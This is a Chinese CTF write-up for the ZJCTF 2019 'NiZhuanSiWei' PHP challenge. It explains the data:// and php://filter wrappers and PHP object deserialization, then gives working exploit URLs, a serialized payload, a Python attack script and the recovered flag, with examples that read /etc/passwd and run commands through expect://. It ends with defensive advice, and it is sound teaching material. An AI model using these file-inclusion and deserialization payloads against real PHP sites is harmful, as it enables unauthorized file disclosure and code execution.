# Writeup 4 [ZJCTF 2019] NiZhuanSiWei

该 **Writeup** 涵盖了题目解法、伪协议语法、反序列化原理及完整攻击过程。



## 一、题目信息

- **题目名称**：NiZhuanSiWei（逆转思维）
- **题目来源**：ZJCTF 2019
- **题目类型**：Web / PHP 代码审计 / 伪协议 / 反序列化
- **靶机地址**：`http://d6c272d7-c304-40f3-855b-3b62283d141c.node5.buuoj.cn:81/`
- **目标**：通过构造特殊输入，读取靶机上的 flag

---

## 二、源码分析

访问靶机，首页显示源码：

```php
 <?php  
$text = $_GET["text"];
$file = $_GET["file"];
$password = $_GET["password"];
if(isset($text)&&(file_get_contents($text,'r')==="welcome to the zjctf")){
    echo "<br><h1>".file_get_contents($text,'r')."</h1></br>";
    if(preg_match("/flag/",$file)){
        echo "Not now!";
        exit(); 
    }else{
        include($file);  //useless.php
        $password = unserialize($password);
        echo $password;
    }
}
else{
    highlight_file(__FILE__);
}
?> 
```

### 代码逻辑

| 步骤 | 条件                                                         | 操作                     | 绕过思路                                |
| :--: | ------------------------------------------------------------ | ------------------------ | --------------------------------------- |
|  1   | `$text` 存在且 `file_get_contents($text) === "welcome to the zjctf"` | 输出读取的内容           | 使用伪协议构造指定内容                  |
|  2   | `$file` 不包含 `"flag"` 字符串                               | `include($file)`         | 包含 `useless.php`（不含 flag）         |
|  3   | 反序列化 `$password` 并输出                                  | `unserialize()` + `echo` | 构造对象，触发 `__tostring()`，读取flag |

---

## 三、伪协议详解

伪协议是 PHP 中用于访问各种输入/输出流的机制，可以通过 `file_get_contents()`、`fopen()`、`include()` 等函数使用。

### 3.1 `data://` 协议

#### 语法

```
data://<mediatype>;base64,<data>
data://text/plain,<data>
```

#### 参数说明

- **`<mediatype>`**：MIME 类型，如 `text/plain`、`text/html`、`image/jpeg`
- **`base64`**：可选，表示后续数据是 Base64 编码的
- **`<data>`**：实际数据内容

#### 示例

```php
// 读取普通文本
file_get_contents('data://text/plain,hello world');
// 返回 "hello world"

// 读取 Base64 编码的内容
file_get_contents('data://text/plain;base64,d2VsY29tZQ==');
// 返回 "welcome"

// 在文件包含中使用
include('data://text/plain,<?php phpinfo(); ?>');
// 执行 PHP 代码
```

#### 本题应用

```php
$text = "data://text/plain,welcome to the zjctf";
file_get_contents($text); // 返回 "welcome to the zjctf"
```

---

### 3.2 `php://filter` 协议

#### 语法

```
php://filter/<过滤器列表>/resource=<文件路径>
```

#### 常用过滤器

| 过滤器                  | 作用                       |
| ----------------------- | -------------------------- |
| `convert.base64-encode` | 将文件内容转为 Base64 编码 |
| `convert.base64-decode` | 解码 Base64 内容           |
| `string.rot13`          | 对内容应用 ROT13 编码      |
| `string.toupper`        | 转为大写                   |
| `string.tolower`        | 转为小写                   |

#### 示例

```php
// 读取 PHP 文件源码（避免执行）
file_get_contents('php://filter/convert.base64-encode/resource=index.php');
// 返回 index.php 的 Base64 编码内容

// 多个过滤器串联
file_get_contents('php://filter/string.toupper|string.rot13/resource=test.txt');

// 在文件包含中使用
include('php://filter/convert.base64-encode/resource=flag.php');
// 会将 flag.php 的 Base64 编码内容当作 PHP 代码执行（通常导致输出乱码，但可用于读取源码）
```

#### 本题应用

```php
$file = "php://filter/convert.base64-encode/resource=useless.php";
include($file); // 将 useless.php 的 Base64 编码内容包含进来（不会执行，但可获取源码）
```

---

### 3.3 其他常见伪协议

| 协议           | 用途                               | 示例                                      |
| -------------- | ---------------------------------- | ----------------------------------------- |
| `php://input`  | 读取 POST 请求体                   | `file_get_contents('php://input')`        |
| `php://memory` | 读写内存数据                       | `fopen('php://memory', 'r+')`             |
| `php://temp`   | 读写临时文件                       | `fopen('php://temp', 'r+')`               |
| `expect://`    | 执行外部命令（需安装 expect 扩展） | `file_get_contents('expect://ls')`        |
| `file://`      | 访问本地文件系统（默认）           | `file_get_contents('file:///etc/passwd')` |

---

## 四、反序列化详解

### 4.1 什么是序列化？

序列化是将 PHP 变量（对象、数组、字符串等）转换为可存储或传输的字符串格式。

#### 序列化函数

```php
string serialize(mixed $value)
```

#### 序列化格式

| 类型   | 格式                                             | 示例                                     |
| ------ | ------------------------------------------------ | ---------------------------------------- |
| 字符串 | `s:长度:"内容";`                                 | `s:5:"hello";`                           |
| 整数   | `i:值;`                                          | `i:123;`                                 |
| 布尔   | `b:值;`                                          | `b:1;` (true) / `b:0;` (false)           |
| 数组   | `a:元素个数:{键;值;...}`                         | `a:2:{i:0;s:3:"cat";i:1;s:3:"dog";}`     |
| 对象   | `O:类名长度:"类名":属性个数:{属性名;属性值;...}` | `O:4:"User":1:{s:4:"name";s:5:"Alice";}` |

#### 示例

```php
class User {
    public $name;
    public $age;
}
$user = new User();
$user->name = "Alice";
$user->age = 20;
echo serialize($user);
// 输出: O:4:"User":2:{s:4:"name";s:5:"Alice";s:3:"age";i:20;}
```

---

### 4.2 什么是反序列化？

反序列化是将序列化字符串还原为 PHP 变量。

#### 反序列化函数

```php
mixed unserialize(string $str)
```

#### 示例

```php
$str = 'O:4:"User":2:{s:4:"name";s:5:"Alice";s:3:"age";i:20;}';
$user = unserialize($str);
echo $user->name; // 输出 "Alice"
```

---

### 4.3 PHP 魔术方法

在反序列化过程中，如果类定义了特定的魔术方法，它们会在特定时机自动调用。

| 魔术方法               | 触发时机                           |
| ---------------------- | ---------------------------------- |
| `__construct()`        | 创建对象时（反序列化时不自动调用） |
| `__destruct()`         | 对象销毁时                         |
| `__toString()`         | 对象被当作字符串使用时             |
| `__wakeup()`           | 反序列化恢复对象时                 |
| `__sleep()`            | 序列化之前                         |
| `__get($name)`         | 读取不可访问属性时                 |
| `__set($name, $value)` | 写入不可访问属性时                 |
| `__call($name, $args)` | 调用不可访问方法时                 |

#### 本题重点：`__toString()`

```php
class Flag {
    public $file;
    public function __tostring() {
        if(isset($this->file)) {
            echo file_get_contents($this->file);
        }
        return "U R SO CLOSE !///COME ON PLZ";
    }
}
```

当 `Flag` 对象被 `echo` 时（对象被当作字符串使用时），自动调用 `__tostring()`，从而读取 `$this->file` 指定的文件。

---

### 4.4 反序列化漏洞原理

如果程序接收用户输入的序列化字符串并直接 `unserialize()`，攻击者可以：

1. 构造恶意对象
2. 设置对象属性为敏感值（如文件路径）
3. 触发魔术方法（如 `__toString()`、`__destruct()`）执行恶意操作

#### 本题利用

```php
$password = unserialize($_GET['password']);
echo $password;  // 触发 __toString()
```

攻击者构造：

```php
$obj = new Flag();
$obj->file = "php://filter/convert.base64-encode/resource=flag.php";
echo serialize($obj);
// 输出: O:4:"Flag":1:{s:4:"file";s:52:"php://filter/convert.base64-encode/resource=flag.php";}
```

---

## 五、完整攻击步骤

### 5.1 获取 `useless.php` 源码

```
http://d6c272d7-c304-40f3-855b-3b62283d141c.node5.buuoj.cn:81/?text=data://text/plain,welcome%20to%20the%20zjctf&file=php://filter/convert.base64-encode/resource=useless.php
```

页面返回：

```
welcome to the zjctf

PD9waHAgIAoKY2xhc3MgRmxhZ3sgIC8vZmxhZy5waHAgIAogICAgcHVibGljICRmaWxlOyAgCiAgICBwdWJsaWMgZnVuY3Rpb24gX190b3N0cmluZygpeyAgCiAgICAgICAgaWYoaXNzZXQoJHRoaXMtPmZpbGUpKXsgIAogICAgICAgICAgICBlY2hvIGZpbGVfZ2V0X2NvbnRlbnRzKCR0aGlzLT5maWxlKTsgCiAgICAgICAgICAgIGVjaG8gIjxicj4iOwogICAgICAgIHJldHVybiAoIlUgUiBTTyBDTE9TRSAhLy8vQ09NRSBPTiBQTFoiKTsKICAgICAgICB9ICAKICAgIH0gIAp9ICAKPz4gIAo=
```

解码 Base64 字符串，得到 useless.php 的源码：

```php
<?php  

class Flag{  //flag.php  
    public $file;  
    public function __tostring(){  
        if(isset($this->file)){  
            echo file_get_contents($this->file); 
            echo "<br>";
        return ("U R SO CLOSE !///COME ON PLZ");
        }  
    }  
}  
?>  
```

类Flag和函数 __tostring()

---

### 5.2 构造反序列化 payload

```php
$obj = new Flag();
$obj->file = "php://filter/convert.base64-encode/resource=flag.php";
echo serialize($obj);
// O:4:"Flag":1:{s:4:"file";s:52:"php://filter/convert.base64-encode/resource=flag.php";}
```

---

### 5.3 发送完整请求

```
http://d6c272d7-c304-40f3-855b-3b62283d141c.node5.buuoj.cn:81/?text=data://text/plain,welcome%20to%20the%20zjctf&file=useless.php&password=O%3A4%3A%22Flag%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A52%3A%22php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dflag.php%22%3B%7D
```

**参数说明**：

- `text`：用 `data://` 协议返回指定字符串
- `file`：包含 `useless.php`（不含 `flag` 字符串）
- `password`：序列化的 `Flag` 对象，`$file` 指向 `flag.php` 的 Base64 编码读取

页面返回：

```
welcome to the zjctf

PGJyPm9oIHUgZmluZCBpdCA8L2JyPgoKPCEtLWJ1dCBpIGNhbnQgZ2l2ZSBpdCB0byB1IG5vdy0tPgoKPD9waHAKCmlmKDI9PT0zKXsgIAoJcmV0dXJuICgiZmxhZ3sxOWRjNDczYi01OTdiLTQ2NTAtOTA2OC01MjE0NmFiYzJjYjN9Iik7Cn0KCj8+Cg==
U R SO CLOSE !///COME ON PLZ
```

---

### 5.4 解码返回的 Base64

页面返回的内容中包含一段 Base64 字符串：

```
PGJyPm9oIHUgZmluZCBpdCA8L2JyPgoKPCEtLWJ1dCBpIGNhbnQgZ2l2ZSBpdCB0byB1IG5vdy0tPgoKPD9waHAKCmlmKDI9PT0zKXsgIAoJcmV0dXJuICgiZmxhZ3sxOWRjNDczYi01OTdiLTQ2NTAtOTA2OC01MjE0NmFiYzJjYjN9Iik7Cn0KCj8+Cg==
```

Base64 解码后，得到：

```html
<br>oh u find it </br>

<!--but i cant give it to u now-->

<?php

if(2===3){  
	return ("flag{19dc473b-597b-4650-9068-52146abc2cb3}");
}

?>
```

---

### 获得 flag：

```
flag{19dc473b-597b-4650-9068-52146abc2cb3}
```

---

## 六、完整的攻击脚本（Python）

```python
import requests
import base64
import re

url = "http://d6c272d7-c304-40f3-855b-3b62283d141c.node5.buuoj.cn:81/"

# 已知 useless.php 的类名
class_name = "Flag"
target_file = "php://filter/convert.base64-encode/resource=flag.php"

# 构造序列化 payload
serialized = f'O:{len(class_name)}:"{class_name}":1:{{s:4:"file";s:{len(target_file)}:"{target_file}";}}'
print(f"序列化 payload: {serialized}")

# 发送请求
params = {
    "text": "data://text/plain,welcome to the zjctf",
    "file": "useless.php",
    "password": serialized
}
r = requests.get(url, params=params)

# 提取 Base64（长度至少40字符）
b64_pattern = r'[A-Za-z0-9+/]{40,}={0,2}'
b64_match = re.search(b64_pattern, r.text)
if b64_match:
    b64_str = b64_match.group(0)
    # 补齐长度
    missing_padding = len(b64_str) % 4
    if missing_padding:
        b64_str += '=' * (4 - missing_padding)

    decoded = base64.b64decode(b64_str).decode('utf-8')
    print("\n=== flag.php 内容 ===")
    print(decoded)

    # 提取 flag
    flag_match = re.search(r'flag\{[^}]+\}', decoded)
    if flag_match:
        print(f"\n✅ Flag: {flag_match.group()}")
else:
    print("未找到 Base64 内容")
    print("原始返回:", r.text[:500])
```

运行结果：

```python
序列化 payload: O:4:"Flag":1:{s:4:"file";s:52:"php://filter/convert.base64-encode/resource=flag.php";}

=== flag.php 内容 ===
<br>oh u find it </br>

<!--but i cant give it to u now-->

<?php

if(2===3){  
	return ("flag{19dc473b-597b-4650-9068-52146abc2cb3}");
}

?>


✅ Flag: flag{19dc473b-597b-4650-9068-52146abc2cb3}

进程已结束，退出代码为 0
```



---

## 七、题目总结

### 7.1 核心知识点

| 知识点                  | 说明                                    |
| ----------------------- | --------------------------------------- |
| `data://` 协议          | 让 `file_get_contents()` 返回任意字符串 |
| `php://filter` 协议     | 读取 PHP 文件源码（Base64 编码）        |
| 反序列化                | 将序列化字符串还原为对象                |
| `__toString()` 魔术方法 | 对象被当作字符串时自动调用              |
| 伪协议链                | 多层组合达到最终目的                    |

### 7.2 防御措施

1. 禁用危险伪协议：`allow_url_fopen = Off`、`allow_url_include = Off`
2. 不直接反序列化用户的输入
3. 对魔术方法中的敏感操作进行权限校验
4. 使用白名单限制可包含的文件

---

**最终 Flag**：

```
flag{19dc473b-597b-4650-9068-52146abc2cb3}
```
